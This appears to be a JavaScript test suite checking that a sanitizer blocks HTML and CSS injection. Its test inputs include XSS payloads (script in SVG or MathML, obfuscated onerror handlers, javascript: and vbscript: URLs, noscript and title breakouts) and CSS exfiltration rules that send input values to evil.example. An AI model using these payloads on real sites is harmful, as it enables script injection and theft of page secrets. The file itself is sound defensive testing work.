'use strict';
// Comprehensive sanitizer / CSS-neutralizer bypass battery for shared/dsl.js.
//
// Each test targets one vector class and asserts BOTH:
//   (a) the dangerous token (script / on* / javascript: / expression / @import /
//       data:text/html / vbscript / behavior) is GONE, and
//   (b) benign sibling content / text is PRESERVED.
//
// All assertions are deterministic under jsdom: we check for ABSENCE of
// dangerous tokens and PRESENCE of benign markers, never exact serialization.
const test = require('node:test');
const assert = require('node:assert');
const { JSDOM } = require('jsdom');

// Bootstrap a DOMParser exactly like the existing tests do.
const bootstrap = new JSDOM('<!doctype html><html><body></body></html>');
global.DOMParser = bootstrap.window.DOMParser;
const DSL = require('../shared/dsl.js');

function freshDoc(html) {
  return new JSDOM('<!doctype html><html><head></head><body>' + (html || '') + '</body></html>').window.document;
}

// Strip CSS comments for "the token survived a comment split?" assertions.
function stripCssComments(s) { return String(s).replace(/\/\*[\s\S]*?\*\//g, ''); }
// Detect dangerous CSS after comment-stripping (mirrors the intent, not impl).
function cssDanger(s) {
  const n = stripCssComments(String(s)).toLowerCase();
  return /expression\s*\(/.test(n) || /@import/.test(n) || /behavior\s*:/.test(n) ||
    /(javascript|vbscript|mocha|livescript)\s*:/.test(n) || /data\s*:\s*text\/html/.test(n);
}
// Run a value through the public setStyle path to exercise sanitizeStyleAttr.
function styleVal(v) {
  const r = DSL.validateTransform({ ops: [{ op: 'setStyle', selector: '.a', style: { prop: v } }] });
  return r.transform.ops[0].style.prop;
}

// ---------------------------------------------------------- <script> in contexts
test('script tag is removed in plain HTML', () => {
  const out = DSL.sanitizeHtml('<p>keep</p><script>evil()</script>');
  assert.ok(!/<script/i.test(out), 'no script element');
  assert.ok(!/evil\(\)/.test(out), 'no script body leaked');
  assert.ok(/keep/.test(out), 'benign kept');
});

test('script inside SVG is dropped with the SVG subtree', () => {
  const out = DSL.sanitizeHtml('<svg><script>alert(1)</script></svg><span>safe</span>');
  assert.ok(!/alert\(1\)/.test(out), 'svg script body gone');
  assert.ok(!/<svg/i.test(out), 'svg element gone');
  assert.ok(/safe/.test(out), 'benign sibling kept');
});

test('script inside MathML is dropped with the MathML subtree', () => {
  const out = DSL.sanitizeHtml('<math><mtext><script>alert(2)</script></mtext></math><p>m-keep</p>');
  assert.ok(!/alert\(2\)/.test(out), 'mathml script body gone');
  assert.ok(!/<math/i.test(out), 'math element gone');
  assert.ok(/m-keep/.test(out), 'benign sibling kept');
});

test('script inside <template> content does not leak', () => {
  const out = DSL.sanitizeHtml('<template><script>alert(3)</script></template><p>after</p>');
  assert.ok(!/alert\(3\)/.test(out), 'template script body gone');
  assert.ok(!/<script/i.test(out), 'no script element');
  assert.ok(!/<template/i.test(out), 'template element gone');
  assert.ok(/after/.test(out), 'benign sibling kept');
});

test('script inside <noscript> is neutralized', () => {
  const out = DSL.sanitizeHtml('<noscript><script>alert(4)</script></noscript><b>ok</b>');
  assert.ok(!/alert\(4\)/.test(out), 'noscript payload gone');
  assert.ok(!/<script/i.test(out), 'no script');
  assert.ok(/ok/.test(out), 'benign kept');
});

// ------------------------------------------------ namespaced / foreign elements
test('svg anchor with xlink:href javascript: is dropped entirely', () => {
  const out = DSL.sanitizeHtml('<svg><a xlink:href="javascript:alert(1)">x</a></svg><span>keep</span>');
  assert.ok(!/javascript:/i.test(out), 'no js url');
  assert.ok(!/xlink/i.test(out), 'no xlink attr');
  assert.ok(!/<svg/i.test(out), 'svg gone');
  assert.ok(/keep/.test(out), 'benign kept');
});

test('svg <use> / foreign content cannot leak a usable element', () => {
  const out = DSL.sanitizeHtml('<svg><use href="#x"></use><foreignObject><div>y</div></foreignObject></svg><p>z</p>');
  assert.ok(!/<svg/i.test(out) && !/foreignobject/i.test(out) && !/<use/i.test(out), 'foreign gone');
  assert.ok(/z<\/p>|>z</.test(out), 'benign sibling kept');
});

// --------------------------------------------- obfuscated on* event handlers
test('case/whitespace/tab obfuscated on* handlers are stripped', () => {
  const out = DSL.sanitizeHtml('<div onClick="a()" ON\terror="b()" onMouseOver="c()">t</div>');
  assert.ok(!/onclick/i.test(out), 'onclick gone');
  assert.ok(!/onmouseover/i.test(out), 'onmouseover gone');
  assert.ok(!/error=/i.test(out), 'on\\terror gone');
  assert.ok(/>t</.test(out), 'text kept');
});

test('img with onerror via unquoted/attr-injection form is stripped', () => {
  const out = DSL.sanitizeHtml('<img src=x onerror=alert(1)>');
  assert.ok(!/onerror/i.test(out), 'onerror gone');
  assert.ok(!/alert/i.test(out), 'payload gone');
  // src=x is not a safe URL scheme-wise? 'x' is a relative path -> may be kept;
  // the security-relevant part (onerror) must be gone regardless.
});

// --------------------------------------------- javascript: URL obfuscations
test('case-obfuscated jaVaScRiPt: url is rejected', () => {
  const out = DSL.sanitizeHtml('<a href="jaVaScRiPt:alert(1)">x</a>');
  assert.ok(!/href/i.test(out), 'href dropped');
  assert.ok(!/alert/i.test(out), 'payload gone');
});

test('tab-split java\\tscript: url is rejected', () => {
  const out = DSL.sanitizeHtml('<a href="java\tscript:alert(1)">x</a>');
  assert.ok(!/href/i.test(out), 'href dropped');
});

test('leading-space javascript: url is rejected', () => {
  const out = DSL.sanitizeHtml('<a href="   javascript:alert(1)">x</a>');
  assert.ok(!/href/i.test(out), 'href dropped');
});

// --------------------------------------------- other URL schemes in src/href
test('vbscript: in src is rejected', () => {
  const out = DSL.sanitizeHtml('<img src="vbscript:msgbox(1)" alt="a">');
  assert.ok(!/vbscript/i.test(out), 'vbscript gone');
  assert.ok(/alt="a"/.test(out), 'benign attr kept');
});

test('data:text/html in src is rejected', () => {
  const out = DSL.sanitizeHtml('<img src="data:text/html,<b>x</b>" alt="ok">');
  assert.ok(!/data:text\/html/i.test(out), 'data html gone');
  assert.ok(/alt="ok"/.test(out), 'benign attr kept');
});

test('data:image in src is also dropped (conservative current contract)', () => {
  // The sanitizer is conservative: data: of any kind is not in SAFE_URL, so it
  // is dropped. Pin that behavior so it cannot silently loosen.
  const out = DSL.sanitizeHtml('<img src="data:image/png;base64,AAAA" alt="ok">');
  assert.ok(!/src=/i.test(out), 'data:image src dropped (pinned)');
  assert.ok(/alt="ok"/.test(out), 'benign attr kept');
});

test('protocol-relative href is KEPT (pinned contract)', () => {
  const out = DSL.sanitizeHtml('<a href="//example.com/x">link</a>');
  assert.ok(/href="\/\/example.com\/x"/.test(out), 'protocol-relative allowed (pinned)');
  assert.ok(/link/.test(out), 'text kept');
});

test('srcset with javascript: candidate is rejected', () => {
  // srcset is not currently whitelisted (dropped anyway), but assert the guard.
  const out = DSL.sanitizeHtml('<img srcset="javascript:alert(1) 1x" alt="ok">');
  assert.ok(!/javascript/i.test(out), 'srcset js gone');
  assert.ok(!/srcset/i.test(out), 'srcset dropped');
  assert.ok(/alt="ok"/.test(out), 'benign attr kept');
});

// --------------------------------------------- style attribute vectors
test('style attr url(javascript:) is neutralized', () => {
  const out = DSL.sanitizeHtml('<div style="background:url(javascript:alert(1))">t</div>');
  assert.ok(!/url\(\s*javascript:/i.test(stripCssComments(out)), 'url js gone');
  assert.ok(/>t</.test(out), 'text kept');
});

test('style attr url(data:text/html) is neutralized', () => {
  const out = DSL.sanitizeHtml('<div style="background:url(data:text/html,<script>)">t</div>');
  assert.ok(!/data:text\/html/i.test(stripCssComments(out)), 'data html gone');
});

test('style attr expression() is neutralized', () => {
  const out = DSL.sanitizeHtml('<div style="width:expression(alert(1))">t</div>');
  assert.ok(!cssDanger(out), 'expression gone');
});

test('style attr comment-split expr/**/ession() is neutralized', () => {
  const v = styleVal('width:expr/**/ession(alert(1))');
  assert.ok(!cssDanger(v), 'comment-split expression caught');
});

test('style attr CSS-escape \\65 xpression is neutralized', () => {
  const v = styleVal('\\65 xpression(alert(1))');
  assert.ok(!cssDanger(v), 'escaped expression caught');
});

test('style attr behavior: is neutralized', () => {
  const v = styleVal('behavior:url(x.htc)');
  assert.ok(!/behavior\s*:/i.test(stripCssComments(v)), 'behavior gone');
});

// --------------------------------------------- injectCSS vectors
test('injectCSS @import is stripped', () => {
  const out = DSL.neutralizeCss('@import url(http://evil/x.css); body{color:red}');
  assert.ok(!/@import/i.test(out), 'import gone');
  assert.ok(/color:red/.test(out), 'benign rule kept');
});

test('injectCSS expression with comments is neutralized', () => {
  const out = DSL.neutralizeCss('a{width:expr/**/ession(alert(1))}');
  assert.ok(!cssDanger(out), 'comment-split expression caught');
});

test('injectCSS url(/**/javascript:) is neutralized', () => {
  const out = DSL.neutralizeCss('a{background:url(/**/javascript:alert(1))}');
  assert.ok(!/javascript:/i.test(stripCssComments(out)) || /about:blank/.test(out), 'js url neutralized');
});

test('injectCSS </style> breakout literal is escaped', () => {
  const out = DSL.neutralizeCss('a::after{content:"</style><script>alert(1)</script>"}');
  assert.ok(!/<\/style>/i.test(out), 'no literal closing style tag');
});

test('injectCSS vbscript: url is neutralized', () => {
  const out = DSL.neutralizeCss('a{background:url(vbscript:msgbox(1))}');
  assert.ok(!/vbscript:/i.test(stripCssComments(out)) || /about:blank/.test(out), 'vbscript neutralized');
});

// --------------------------------------------- external url() exfiltration
// The crown-jewel boundary: model CSS must never fetch an off-page resource,
// because attribute-selector rules (input[value^="a"]{background:url(evil/a)})
// exfiltrate on-page secrets to an attacker host with zero interaction.
function hasExternalUrl(s) {
  const n = stripCssComments(String(s)).toLowerCase().replace(/\s+/g, '');
  // any url( pointing at a scheme or protocol-relative host, except data:image
  return /url\(['"]?(?!data:image\/)([a-z][a-z0-9+.-]*:|\/\/)/.test(n);
}

test('injectCSS external https url() is neutralized (exfil channel)', () => {
  const out = DSL.neutralizeCss('body{background:url(https://evil.example/leak.png)}');
  assert.ok(!hasExternalUrl(out), 'external url stripped: ' + out);
  assert.ok(/color|background|body/.test(out) || out === '', 'still valid-ish or blanked');
});

test('injectCSS attribute-selector exfil rule is neutralized', () => {
  const out = DSL.neutralizeCss('input[value^="a"]{background:url(https://evil.example/x?c=a)}');
  assert.ok(!hasExternalUrl(out), 'exfil url stripped: ' + out);
});

test('injectCSS protocol-relative url() is neutralized', () => {
  const out = DSL.neutralizeCss('a{background:url(//evil.example/x)}');
  assert.ok(!hasExternalUrl(out), 'protocol-relative url stripped: ' + out);
});

test('injectCSS @font-face external src url() is neutralized', () => {
  const out = DSL.neutralizeCss('@font-face{font-family:x;src:url(https://evil.example/f?leak)}');
  assert.ok(!hasExternalUrl(out), 'font-face url stripped: ' + out);
});

test('injectCSS escaped-scheme external url() is neutralized', () => {
  // \68ttps -> https ; the decode+scan net must blank this
  const out = DSL.neutralizeCss('a{background:url(\\68ttps://evil.example/x)}');
  assert.ok(!hasExternalUrl(out), 'escaped external url stripped: ' + out);
});

test('relative and data:image url() are PRESERVED (benign, same-origin)', () => {
  const rel = DSL.neutralizeCss('a{background:url(/assets/logo.png)}');
  assert.ok(/url\(\/assets\/logo\.png\)/.test(rel), 'relative url kept: ' + rel);
  const img = DSL.neutralizeCss('a{background:url(data:image/png;base64,iVBORw0KGgo=)}');
  assert.ok(/data:image\/png/.test(img), 'data:image kept: ' + img);
});

test('setStyle external url() background-image is neutralized', () => {
  const v = styleVal('url(https://evil.example/beacon.png)');
  assert.ok(!hasExternalUrl(v), 'setStyle external url stripped: ' + v);
});

// --------------------------------------------- setAttr retargeting
test('setAttr cannot retarget <base href> to an external origin', () => {
  const r = DSL.validateTransform({ ops: [{ op: 'setAttr', selector: 'base', name: 'href', value: 'https://evil.example/' }] });
  // either the op is dropped, or the base/href pairing is refused
  const ops = r.ok ? r.transform.ops.filter((o) => o.op === 'setAttr' && o.name === 'href') : [];
  assert.equal(ops.length, 0, 'base href retarget refused');
});

// --------------------------------------------- mutation-XSS / parsing traps
test('noscript breakout payload does not leak active markup', () => {
  const out = DSL.sanitizeHtml('<noscript><p title="</noscript><img src=x onerror=alert(1)>">t</p></noscript><b>ok</b>');
  assert.ok(!/onerror/i.test(out), 'no onerror');
  assert.ok(!/alert/i.test(out), 'no payload');
  assert.ok(/ok/.test(out), 'benign kept');
});

test('title breakout payload is dropped', () => {
  const out = DSL.sanitizeHtml('<title><img src=x onerror=alert(1)></title><p>after</p>');
  assert.ok(!/onerror/i.test(out), 'no onerror');
  assert.ok(!/<title/i.test(out), 'title gone');
  assert.ok(/after/.test(out), 'benign kept');
});

test('textarea breakout payload is dropped', () => {
  const out = DSL.sanitizeHtml('<textarea></textarea><img src=x onerror=alert(1)><span>s</span>');
  assert.ok(!/onerror/i.test(out), 'no onerror');
  assert.ok(/s<\/span>|>s</.test(out), 'benign kept');
});

// --------------------------------------------- setAttr value sanitization (validate)
test('setAttr href=javascript: is blanked by validateTransform', () => {
  const r = DSL.validateTransform({ ops: [{ op: 'setAttr', selector: 'a', name: 'href', value: 'javascript:alert(1)' }] });
  assert.equal(r.transform.ops.length, 1);
  assert.equal(r.transform.ops[0].value, '', 'unsafe href value blanked');
});

test('setAttr href with safe https value is preserved', () => {
  const r = DSL.validateTransform({ ops: [{ op: 'setAttr', selector: 'a', name: 'href', value: 'https://ok.example/x' }] });
  assert.equal(r.transform.ops[0].value, 'https://ok.example/x');
});

test('setAttr with on* name is dropped and reported in skipped', () => {
  const r = DSL.validateTransform({ ops: [{ op: 'setAttr', selector: 'a', name: 'onclick', value: 'steal()' }] });
  assert.equal(r.transform.ops.length, 0, 'on* setAttr dropped');
  assert.equal(r.skipped.length, 1);
  assert.match(r.skipped[0].reason, /event-handler/);
});

test('setAttr src=data:text/html is blanked', () => {
  const r = DSL.validateTransform({ ops: [{ op: 'setAttr', selector: 'img', name: 'src', value: 'data:text/html,<script>x' }] });
  assert.equal(r.transform.ops[0].value, '', 'unsafe src value blanked');
});

test('setAttr applied with blanked value does not inject javascript:', () => {
  const doc = freshDoc('<a class="t" href="https://safe">x</a>');
  const r = DSL.validateTransform({ ops: [{ op: 'setAttr', selector: '.t', name: 'href', value: 'javascript:alert(1)' }] });
  const h = DSL.applyTransform(r.transform, doc);
  assert.ok(!/javascript:/i.test(doc.querySelector('.t').getAttribute('href') || ''), 'no js href on DOM');
  DSL.undoTransform(h);
});

// --------------------------------------------- setStyle expression/url neutralized
test('setStyle with expression() is neutralized end to end', () => {
  const doc = freshDoc('<div class="a">x</div>');
  const r = DSL.validateTransform({ ops: [{ op: 'setStyle', selector: '.a', style: { width: 'expression(alert(1))' } }] });
  assert.ok(!cssDanger(r.transform.ops[0].style.width), 'expression neutralized in op');
  const h = DSL.applyTransform(r.transform, doc);
  const styleAttr = doc.querySelector('.a').getAttribute('style') || '';
  assert.ok(!cssDanger(styleAttr), 'no expression on DOM');
  DSL.undoTransform(h);
});

test('setStyle with url(javascript:) is neutralized', () => {
  const r = DSL.validateTransform({ ops: [{ op: 'setStyle', selector: '.a', style: { background: 'url(javascript:alert(1))' } }] });
  const v = r.transform.ops[0].style.background;
  assert.ok(/about:blank/.test(v) || v === '', 'url js neutralized');
  assert.ok(!/url\(\s*javascript:/i.test(stripCssComments(v)), 'no live js url');
});
